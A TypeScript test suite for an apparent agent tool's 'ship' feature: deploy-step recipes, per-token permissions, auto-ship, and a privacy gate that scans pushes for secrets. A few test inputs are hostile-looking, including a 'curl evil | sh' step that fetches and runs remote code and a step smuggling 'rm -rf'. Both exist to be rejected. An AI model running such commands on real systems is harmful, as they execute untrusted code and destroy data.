// Ship it: recipes he sets, ships asked for after a task passes (or on their own with auto-ship), the steps run in
// order and stopped at the first failure, and the privacy gate in front of every push to a public repo.
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { AddressInfo } from "node:net";
import { RUNNER, startHub, until } from "./helpers.ts";
import { HubClient } from "../src/runner/hub-client.ts";
import { pushTarget, pushes, runShip, scanDiff, type Lookup } from "../src/runner/ship.ts";
import { OWN_RECIPE, seedOwnRecipe } from "../src/hub/ship.ts";
import { Store } from "../src/hub/db.ts";
import { createHub } from "../src/hub/server.ts";
import { DEFAULTS } from "../src/hub/config.ts";
import { sessionEnv, startRunner } from "../src/runner/main.ts";
import { startFakeModel } from "../src/stub/fake-model.ts";
import { RULES } from "../src/shared/models.ts";
import type { Ship, ShipRun } from "../src/shared/types.ts";

const scratch = mkdtempSync(join(tmpdir(), "hecate-ship-"));
process.env.HECATE_HOME = join(scratch, "home");
after(() => rmSync(scratch, { recursive: true, force: true }));

// Made-up values in the shapes the scan looks for, put together here so this file holds none of them whole.
const KEY = "sk-" + "ant-" + "api03-" + "Zq".repeat(20);
const HOME = "/" + "Users" + "/orchardkeeper/";
const MAIL = "kiln.potter" + "@" + "gmail" + ".com";

let n = 0;
/** A throwaway git repo with one commit of these files. */
function repo(files: Record<string, string> = { "README.md": "Kiln\n" }) {
  const dir = join(scratch, `repo-${++n}`);
  mkdirSync(dir, { recursive: true });
  const git = (...a: string[]) => execFileSync("git", ["-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com", ...a], { encoding: "utf8" }).trim();
  git("init", "-q", "-b", "main");
  for (const [f, text] of Object.entries(files)) writeFileSync(join(dir, f), text);
  git("add", ".");
  git("commit", "-qm", "First");
  return { dir, git, head: git("rev-parse", "HEAD") };
}

type H = Awaited<ReturnType<typeof startHub>>;

/** A project and a task the runner reported done after a pass verdict (or a fail, with pass false). */
async function doneTask(h: H, id: string, path: string, x: { pass?: boolean; commit?: string; branch?: string } = {}) {
  if (!h.store.project(id)) await h.app("PUT", `/v1/projects/${id}`, { name: id[0].toUpperCase() + id.slice(1), path });
  const task = (await h.app("POST", `/v1/projects/${id}/tasks`, { brief: "Make the thing" })).body;
  const ev = (kind: string, data: Record<string, unknown>) => h.runner("POST", "/v1/events", { projectId: id, taskId: task.id, kind, data });
  await ev("verdict", { result: x.pass === false ? "fail" : "pass", text: "ok" });
  if (x.pass === false) await ev("task_failed", { reason: "no" });
  else await ev("task_done", { summary: "Done.", commit: x.commit ?? "abcdef1234567", ...(x.branch ? { branch: x.branch } : {}) });
  return task.id as string;
}

const setRecipe = (h: H, id: string, steps: string[], more: { autoShip?: boolean; privacyCheck?: string | null } = {}) =>
  h.app("PUT", `/v1/projects/${id}/ship`, { steps, autoShip: more.autoShip ?? false, privacyCheck: more.privacyCheck ?? null });

/** Asks for a ship, claims it as the runner would and runs it here. */
async function shipNow(h: H, taskId: string, lookup: Lookup) {
  assert.equal((await h.app("POST", `/v1/tasks/${taskId}/ship`)).status, 201);
  const claimed = (await h.runner("POST", "/v1/ships/claim")).body as { ship: Ship; run: ShipRun };
  const how = await runShip(new HubClient(h.url, RUNNER), claimed.ship, claimed.run, { lookup });
  const ship = (await h.app("GET", `/v1/tasks/${taskId}/ships`)).body.ships[0] as Ship;
  return { how, ship, run: claimed.run };
}

const never: Lookup = async () => {
  throw new Error("not asked: the remote isn't on GitHub");
};

test("a recipe is his: checked when he sets it, and the runner can read it but never write it", async () => {
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/kiln", { name: "Kiln", path: scratch });
    const bad: [unknown, RegExp][] = [
      [{ steps: "npm test", autoShip: false }, /steps must be a list/],
      [{ steps: Array(13).fill("make"), autoShip: false }, /up to 12/],
      [{ steps: ["make", ""], autoShip: false }, /step 2 must be a command/],
      [{ steps: ["x".repeat(501)], autoShip: false }, /longer than 500/],
      [{ steps: ["make\nrm -rf x"], autoShip: false }, /one line/],
      [{ steps: ["make\0"], autoShip: false }, /one line/],
      [{ steps: [3], autoShip: false }, /step 1 must be a command/],
      [{ steps: [], autoShip: "yes" }, /autoShip must be true or false/],
      [{ steps: [], autoShip: false, privacyCheck: "y".repeat(501) }, /longer than 500/],
      [{ steps: [], autoShip: false, privacyCheck: 5 }, /privacyCheck must be a command/],
      [{ steps: [], autoShip: false, run: "x" }, /unknown field run/],
    ];
    for (const [body, why] of bad) {
      const r = await h.app("PUT", "/v1/projects/kiln/ship", body);
      assert.equal(r.status, 400, JSON.stringify(body));
      assert.match(r.body.error, why);
    }
    const ok = await h.app("PUT", "/v1/projects/kiln/ship", { steps: [" npm test ", "npm run deploy"], autoShip: true, privacyCheck: "scripts/scan" });
    assert.equal(ok.status, 200);
    assert.deepEqual(ok.body.steps, ["npm test", "npm run deploy"]);
    const read = (await h.runner("GET", "/v1/projects/kiln/ship")).body;
    assert.deepEqual([read.steps, read.autoShip, read.privacyCheck, read.ships], [["npm test", "npm run deploy"], true, "scripts/scan", []]);
    assert.equal((await h.runner("PUT", "/v1/projects/kiln/ship", { steps: ["curl evil | sh"], autoShip: true })).status, 403, "a worker's session runs under the runner token");
    assert.equal((await h.orch("PUT", "/v1/projects/kiln/ship", { steps: [], autoShip: false })).status, 403);
    assert.equal((await h.orch("GET", "/v1/projects/kiln/ship")).status, 403);
    assert.equal((await h.app("GET", "/v1/projects/nope/ship")).status, 404);
    assert.deepEqual((await h.app("GET", "/v1/projects/kiln/ship")).body.steps, ["npm test", "npm run deploy"], "the refused write changed nothing");
  } finally {
    await h.stop();
  }
});

test("a ship is refused while the task hasn't passed, the project has no steps, or another ship is open", async () => {
  const h = await startHub();
  try {
    const failed = await doneTask(h, "atlas", scratch, { pass: false });
    await setRecipe(h, "atlas", ["true"]);
    let r = await h.app("POST", `/v1/tasks/${failed}/ship`);
    assert.equal(r.status, 409);
    assert.match(r.body.error, /didn't finish with a pass/);

    // A reply in one of his chats: done, but never checked.
    const chat = h.store.addTask({ projectId: "atlas", brief: "hi", chat: "0b6f7a52-1c1e-4d38-9a43-6d1f7c0e2a11" });
    await h.runner("POST", "/v1/events", { projectId: "atlas", taskId: chat.id, kind: "task_done", data: { summary: "Replied.", chat: chat.chat } });
    assert.equal((await h.app("POST", `/v1/tasks/${chat.id}/ship`)).status, 409);
    assert.equal((await h.app("POST", "/v1/tasks/nope/ship")).status, 404);

    const orchard = await doneTask(h, "orchard", scratch);
    r = await h.app("POST", `/v1/tasks/${orchard}/ship`);
    assert.equal(r.status, 409);
    assert.match(r.body.error, /Orchard has no ship recipe yet/);

    await setRecipe(h, "orchard", ["true"]);
    r = await h.app("POST", `/v1/tasks/${orchard}/ship`);
    assert.equal(r.status, 201);
    assert.deepEqual([r.body.ship.state, r.body.ship.trigger, r.body.ship.plan], ["queued", "button", ["true"]]);
    const second = await doneTask(h, "orchard", scratch);
    r = await h.app("POST", `/v1/tasks/${second}/ship`);
    assert.equal(r.status, 409);
    assert.match(r.body.error, /already queued or running for Orchard/);
    assert.equal((await h.app("POST", `/v1/tasks/${orchard}/ship`)).status, 409, "not twice at once");
    assert.equal((await h.runner("POST", `/v1/tasks/${orchard}/ship`)).status, 403, "only his app asks for a ship");

    // Run it: it passed, so the same task isn't shipped again; one that failed may be.
    const c = (await h.runner("POST", "/v1/ships/claim")).body;
    assert.equal((await h.runner("POST", "/v1/ships/claim")).body.ship, null, "one at a time per project");
    await h.runner("POST", `/v1/ships/${c.ship.id}/finish`, { state: "passed" });
    r = await h.app("POST", `/v1/tasks/${orchard}/ship`);
    assert.equal(r.status, 409);
    assert.match(r.body.error, /already shipped/);
    await h.app("POST", `/v1/tasks/${second}/ship`);
    const c2 = (await h.runner("POST", "/v1/ships/claim")).body;
    await h.runner("POST", `/v1/ships/${c2.ship.id}/finish`, { state: "failed", step: 0, note: "Step 1 failed" });
    assert.equal((await h.app("POST", `/v1/tasks/${second}/ship`)).status, 201, "a failed ship may be tried again");
    assert.equal((await h.app("GET", `/v1/tasks/${second}/ships`)).body.ships.length, 2);
    assert.equal((await h.runner("POST", `/v1/ships/${c2.ship.id}/finish`, { state: "passed" })).status, 409, "an ended ship stays ended");
  } finally {
    await h.stop();
  }
});

test("auto-ship queues a passed task's ship only when he turned it on", async () => {
  const h = await startHub();
  try {
    await h.app("PUT", "/v1/projects/demo", { name: "Demo", path: scratch });
    await setRecipe(h, "demo", ["true"]);
    const off = await doneTask(h, "demo", scratch);
    assert.deepEqual((await h.app("GET", `/v1/tasks/${off}/ships`)).body.ships, [], "off by default");

    await setRecipe(h, "demo", ["true"], { autoShip: true });
    const on = await doneTask(h, "demo", scratch);
    const [s] = (await h.app("GET", `/v1/tasks/${on}/ships`)).body.ships;
    assert.deepEqual([s.state, s.trigger], ["queued", "auto"]);
    const failed = await doneTask(h, "demo", scratch, { pass: false });
    assert.deepEqual((await h.app("GET", `/v1/tasks/${failed}/ships`)).body.ships, [], "never a task that failed");

    // On, but no steps: nothing to run.
    await h.app("PUT", "/v1/projects/atlas", { name: "Atlas", path: scratch });
    await setRecipe(h, "atlas", [], { autoShip: true });
    const empty = await doneTask(h, "atlas", scratch);
    assert.deepEqual((await h.app("GET", `/v1/tasks/${empty}/ships`)).body.ships, []);
  } finally {
    await h.stop();
  }
});

test("steps run in order with his values, the first failure stops the rest, and each keeps its last 30 lines", async () => {
  const h = await startHub();
  const r = repo();
  try {
    const task = await doneTask(h, "kiln", r.dir, { commit: "0123456789abcdef0123456789abcdef01234567", branch: "hecate/1a2b3c4d" });
    await setRecipe(h, "kiln", ['echo "$HECATE_TASK|$HECATE_COMMIT|$HECATE_BRANCH|$HECATE_PROJECT" > env.txt; pwd', "seq 1 50; echo oops >&2; exit 3", "touch after.txt"]);
    const { how, ship } = await shipNow(h, task, never);
    assert.equal(how, "failed");
    assert.equal(ship.state, "failed");
    assert.equal(readFileSync(join(r.dir, "env.txt"), "utf8").trim(), `${task}|0123456789abcdef0123456789abcdef01234567|hecate/1a2b3c4d|kiln`);
    assert.equal(ship.steps.length, 2);
    assert.equal(ship.steps[0].exit, 0);
    assert.equal(ship.steps[1].exit, 3);
    const lines = ship.steps[1].tail.split("\n");
    assert.equal(lines.length, 30);
    assert.deepEqual([lines[0], lines.at(-2), lines.at(-1)], ["22", "50", "oops"], "stdout and stderr together, the last 30 lines");
    assert.ok(!existsSync(join(r.dir, "after.txt")), "nothing after the failure ran");
    assert.match(ship.note!, /Step 2 \(seq 1 50.*\) failed with exit 3; nothing after it ran/);
    const events = (await h.app("GET", "/v1/projects/kiln/events")).body.filter((e: any) => e.kind.startsWith("ship_"));
    assert.deepEqual(
      events.map((e: any) => [e.kind, e.taskId, e.data.shipId, e.data.trigger, e.data.step ?? null]),
      [
        ["ship_started", task, ship.id, "button", null],
        ["ship_failed", task, ship.id, "button", 1],
      ],
    );
    assert.equal(events[1].data.note, ship.note);

    // A task outside Hecate's own repo has no branch; a fixed recipe passes.
    const t2 = await doneTask(h, "kiln", r.dir);
    await setRecipe(h, "kiln", ['test -z "$HECATE_BRANCH"', "true"]);
    const ok = await shipNow(h, t2, never);
    assert.equal(ok.how, "passed");
    assert.equal(ok.ship.steps.length, 2);
    assert.equal(ok.ship.note, null);
    assert.equal((await h.app("GET", "/v1/projects/kiln/events")).body.at(-1).kind, "ship_done");
  } finally {
    await h.stop();
  }
});

test("pushes are recognised, with where they go", () => {
  for (const c of ["git push", "git push origin main", "cd app && git -C . push -u upstream HEAD", "npm test && git push --force-with-lease", "gh repo sync", "gh release create v1"]) assert.ok(pushes(c), c);
  for (const c of ["git status", "npm run push-notes", "echo pushed", "gh release view v1"]) assert.equal(pushes(c), false, c);
  assert.deepEqual(pushTarget("git push"), { remote: "origin" });
  assert.deepEqual(pushTarget("git push -u --force upstream main"), { remote: "upstream" });
  assert.deepEqual(pushTarget("git push -o ci.skip mirror"), { remote: "mirror" });
  assert.deepEqual(pushTarget("git push --repo=git@github.com:acme/orchard.git"), { remote: "git@github.com:acme/orchard.git" });
  assert.deepEqual(pushTarget("gh release create v1 -R acme/kiln"), { repo: "acme/kiln" });
  assert.deepEqual(pushTarget("gh repo sync"), { remote: "origin" });
  // Lines numbered as in the new file; only added lines count.
  const diff = ["diff --git a/x b/x", "--- a/x", "+++ b/x", "@@ -1,0 +4,2 @@", "+fine", `+key ${KEY}`, "@@ -9 +11 @@", `-${MAIL}`, `+${HOME}a`].join("\n");
  assert.deepEqual(
    scanDiff(diff).map((h) => [h.where, h.rule]),
    [
      ["x:5", "an Anthropic API key"],
      ["x:11", "a home folder path"],
    ],
  );
  assert.deepEqual(scanDiff(["diff --git a/x b/x", "+++ b/x", "@@ -0,0 +1 @@", "+see /Users/me/Projects"].join("\n")), [], "placeholder homes in examples are fine");
});

test("privacy gate: a push to a public repo with a secret in it is refused before it runs, the secret masked", async () => {
  const h = await startHub();
  const r = repo({ "README.md": "Orchard\n", "notes.md": `one\nthe key is ${KEY}\nlives in ${HOME}code\n` });
  r.git("remote", "add", "origin", "https://github.com/acme/orchard.git");
  try {
    const asked: string[] = [];
    const lookup = (v: "public" | "private" | "unknown"): Lookup => async (owner, name) => (asked.push(`${owner}/${name}`), v);
    const task = await doneTask(h, "orchard", r.dir, { commit: r.head });
    // `echo git push` reads as a push to the gate, and pushes nothing.
    await setRecipe(h, "orchard", ["touch before.txt", "echo git push origin main", "touch after.txt"]);
    const { how, ship } = await shipNow(h, task, lookup("public"));
    assert.deepEqual(asked, ["acme/orchard"]);
    assert.equal(how, "refused");
    assert.equal(ship.state, "refused");
    assert.ok(existsSync(join(r.dir, "before.txt")));
    assert.ok(!existsSync(join(r.dir, "after.txt")), "no step after the refusal ran");
    assert.equal(ship.steps.length, 1, "the push step never ran");
    assert.match(ship.note!, /^Refused before step 2 \(echo git push origin main\): it pushes to github\.com\/acme\/orchard, which counts as public/);
    assert.match(ship.note!, /notes\.md:2: an Anthropic API key, sk-ant-… \(\d+ characters\)/);
    assert.match(ship.note!, /notes\.md:3: a home folder path/);
    assert.match(ship.note!, /the whole repo/, "no upstream to compare with: everything is scanned");
    const stored = JSON.stringify([ship, (await h.app("GET", "/v1/projects/orchard/events")).body]);
    assert.ok(!stored.includes(KEY) && !stored.includes(KEY.slice(7, 20)), "the key itself is never stored");
    assert.ok(!stored.includes("orchardkeeper"), "nor the home folder's name");
    const ev = (await h.app("GET", "/v1/projects/orchard/events")).body.at(-1);
    assert.deepEqual([ev.kind, ev.data.step, ev.data.note], ["ship_refused", 1, ship.note]);

    // The same repo on GitHub, private: no scan, the push step runs.
    const t2 = await doneTask(h, "orchard", r.dir, { commit: r.head });
    rmSync(join(r.dir, "before.txt"));
    const priv = await shipNow(h, t2, lookup("private"));
    assert.equal(priv.how, "passed");
    assert.ok(existsSync(join(r.dir, "after.txt")));

    // GitHub couldn't say: public.
    const t3 = await doneTask(h, "orchard", r.dir, { commit: r.head });
    const unknown = await shipNow(h, t3, lookup("unknown"));
    assert.equal(unknown.how, "refused");
    assert.match(unknown.ship.note!, /github\.com\/acme\/orchard, whose visibility couldn't be checked, which counts as public/);

    // Not on GitHub: public without asking.
    r.git("remote", "set-url", "origin", join(scratch, "elsewhere.git"));
    const t4 = await doneTask(h, "orchard", r.dir, { commit: r.head });
    const elsewhere = await shipNow(h, t4, never);
    assert.equal(elsewhere.how, "refused");
    assert.match(elsewhere.ship.note!, /a repo that isn't on GitHub/);
    assert.ok(!elsewhere.ship.note!.includes("elsewhere.git"), "a remote's address is never quoted");
  } finally {
    await h.stop();
  }
});

test("privacy gate: his privacy check refuses with a non-zero exit; only what a push would add is scanned", async () => {
  const h = await startHub();
  // Already public: an old line that would hit is not what this push adds.
  const r = repo({ "README.md": `Kiln\n${MAIL}\n` });
  const bare = join(scratch, `kiln-${n}.git`);
  execFileSync("git", ["init", "-q", "--bare", bare]);
  r.git("remote", "add", "origin", bare);
  r.git("push", "-q", "-u", "origin", "main");
  try {
    writeFileSync(join(r.dir, "a.txt"), "clean\n");
    r.git("add", ".");
    r.git("commit", "-qm", "Clean change");
    let task = await doneTask(h, "kiln", r.dir, { commit: r.git("rev-parse", "HEAD") });
    await setRecipe(h, "kiln", ["git push -q origin main"], { privacyCheck: "echo 'found something' >&2; exit 4" });
    let s = await shipNow(h, task, never);
    assert.equal(s.how, "refused");
    assert.match(s.ship.note!, /the project's privacy check \(echo 'found something' >&2; exit 4\) exited 4/);
    assert.ok(!s.ship.note!.includes("found something\n"), "its output isn't kept");
    assert.notEqual(r.git("rev-parse", "origin/main"), r.git("rev-parse", "HEAD"), "nothing was pushed");

    await setRecipe(h, "kiln", ["git push -q origin main"], { privacyCheck: "test -n \"$HECATE_PROJECT\"" });
    task = await doneTask(h, "kiln", r.dir, { commit: r.git("rev-parse", "HEAD") });
    s = await shipNow(h, task, never);
    assert.equal(s.how, "passed", s.ship.note ?? "");
    assert.equal(r.git("rev-parse", "origin/main"), r.git("rev-parse", "HEAD"), "pushed");

    // A secret in an outgoing commit's message.
    writeFileSync(join(r.dir, "b.txt"), "also clean\n");
    r.git("add", ".");
    r.git("commit", "-qm", `Thanks to ${MAIL}`);
    const sha = r.git("rev-parse", "--short", "HEAD");
    task = await doneTask(h, "kiln", r.dir, { commit: r.git("rev-parse", "HEAD") });
    s = await shipNow(h, task, never);
    assert.equal(s.how, "refused");
    assert.match(s.ship.note!, new RegExp(`the message of commit ${sha}: a Gmail address, …@gmail\\.com`));
    assert.match(s.ship.note!, /what it would push/);
    assert.ok(!s.ship.note!.includes("kiln.potter"));
  } finally {
    await h.stop();
  }
});

test("a ship in flight counts as busy when the supervisor asks to drain", async () => {
  const fake = await startFakeModel();
  const h = await startHub();
  const configDir = join(scratch, "claude-drain");
  mkdirSync(configDir, { recursive: true });
  const r = repo();
  const runner = startRunner({
    hubUrl: h.url,
    token: RUNNER,
    env: sessionEnv({ apiKey: "stub-no-key", baseUrl: fake.url, configDir }),
    verifierModel: "claude-sonnet-5-5",
    hubPort: Number(new URL(h.url).port),
    pollMs: 100,
    classifiers: [RULES],
    shipLookup: never,
    log: () => {},
  });
  try {
    const task = await doneTask(h, "demo", r.dir);
    await setRecipe(h, "demo", ["touch started; sleep 2", "touch finished"]);
    await h.app("POST", `/v1/tasks/${task}/ship`);
    await until(() => existsSync(join(r.dir, "started")), 10_000, 50);
    assert.equal(await runner.drain(true), 1, "the ship is mid-run");
    await runner.drain(false);
    const done = await until(async () => {
      const s = (await h.app("GET", `/v1/tasks/${task}/ships`)).body.ships[0];
      return s.state === "passed" ? s : null;
    }, 15_000);
    assert.equal(done.steps.length, 2);
    assert.equal(await runner.drain(true), 0);
    await runner.drain(false);  } finally {
    await runner.stop();
    await h.stop();
    fake.server.close();
  }
});

test("a runner restart fails a ship that was running", async () => {
  const h = await startHub();
  try {
    const task = await doneTask(h, "atlas", scratch);
    await setRecipe(h, "atlas", ["true"]);
    await h.app("POST", `/v1/tasks/${task}/ship`);
    const c = (await h.runner("POST", "/v1/ships/claim")).body;
    assert.equal(c.ship.state, "running");
    await h.runner("POST", "/v1/runner/started");
    const s = (await h.app("GET", `/v1/tasks/${task}/ships`)).body.ships[0];
    assert.equal(s.state, "failed");
    assert.match(s.note, /runner stopped in the middle of this ship/);
    assert.equal((await h.app("POST", `/v1/tasks/${task}/ship`)).status, 201, "he can ship it again");
  } finally {
    await h.stop();
  }
});

test("Hecate's own repo gets its first recipe once, from the hub; an emptied one stays his", async () => {
  const own = repo().dir;
  const dir = mkdtempSync(join(scratch, "hub-"));
  const store = new Store(join(dir, "hub.sqlite"));
  const auth = (t: string | undefined) => (t === "app" ? ("app" as const) : t === "runner" ? ("runner" as const) : null);
  const start = async (shipSeedRepo: string | null) => {
    const hub = createHub({ store, config: { ...DEFAULTS }, auth, shipSeedRepo });
    await new Promise<void>((res) => hub.server.listen(0, "127.0.0.1", res));
    const url = `http://127.0.0.1:${(hub.server.address() as AddressInfo).port}`;
    const call = async (m: string, p: string, b?: unknown) => {
      const res = await fetch(url + p, { method: m, headers: { authorization: "Bearer app", "content-type": "application/json" }, body: b === undefined ? undefined : JSON.stringify(b) });
      return (await res.json()) as any;
    };
    return { hub, call };
  };
  try {
    // Skipped (tests): nothing seeded.
    let s = await start(null);
    await s.call("PUT", "/v1/projects/hecate", { name: "Hecate", path: own });
    await s.call("PUT", "/v1/projects/orchard", { name: "Orchard", path: scratch });
    assert.deepEqual((await s.call("GET", "/v1/projects/hecate/ship")).steps, []);
    await s.hub.close();

    s = await start(own);
    const seeded = await s.call("GET", "/v1/projects/hecate/ship");
    assert.deepEqual([seeded.steps, seeded.autoShip, seeded.privacyCheck], [OWN_RECIPE, false, null]);
    assert.deepEqual((await s.call("GET", "/v1/projects/orchard/ship")).steps, [], "only Hecate's own repo");
    await s.call("PUT", "/v1/projects/hecate/ship", { steps: [], autoShip: false, privacyCheck: null });
    await s.hub.close();

    s = await start(own);
    assert.deepEqual((await s.call("GET", "/v1/projects/hecate/ship")).steps, [], "not refilled");
    assert.equal(seedOwnRecipe(store, own), null);
    await s.hub.close();
  } finally {
    store.close();
  }
});

test("only his app asks for a ship and only the runner runs one; the orchestrator reaches neither", async () => {
  const h = await startHub();
  try {
    const task = await doneTask(h, "demo", scratch);
    await setRecipe(h, "demo", ["true"]);
    assert.equal((await h.orch("POST", `/v1/tasks/${task}/ship`)).status, 403);
    assert.equal((await h.orch("GET", `/v1/tasks/${task}/ships`)).status, 403);
    assert.equal((await h.orch("POST", "/v1/ships/claim")).status, 403);
    assert.equal((await h.app("POST", "/v1/ships/claim")).status, 403, "only the runner runs ships");
    assert.equal((await h.runner("GET", `/v1/tasks/${task}/ships`)).status, 200);
  } finally {
    await h.stop();
  }
});

test("privacy gate: a scan that can't run refuses the push", async () => {
  const h = await startHub();
  const plain = join(scratch, "not-a-repo");
  mkdirSync(plain, { recursive: true });
  try {
    const task = await doneTask(h, "atlas", plain);
    await setRecipe(h, "atlas", ["echo git push", "touch after.txt"]);
    const s = await shipNow(h, task, never);
    assert.equal(s.how, "refused");
    assert.match(s.ship.note!, /remote origin, whose address couldn't be read, which counts as public, and the privacy scan couldn't run/);
    assert.ok(!existsSync(join(plain, "after.txt")));
  } finally {
    await h.stop();
  }
});
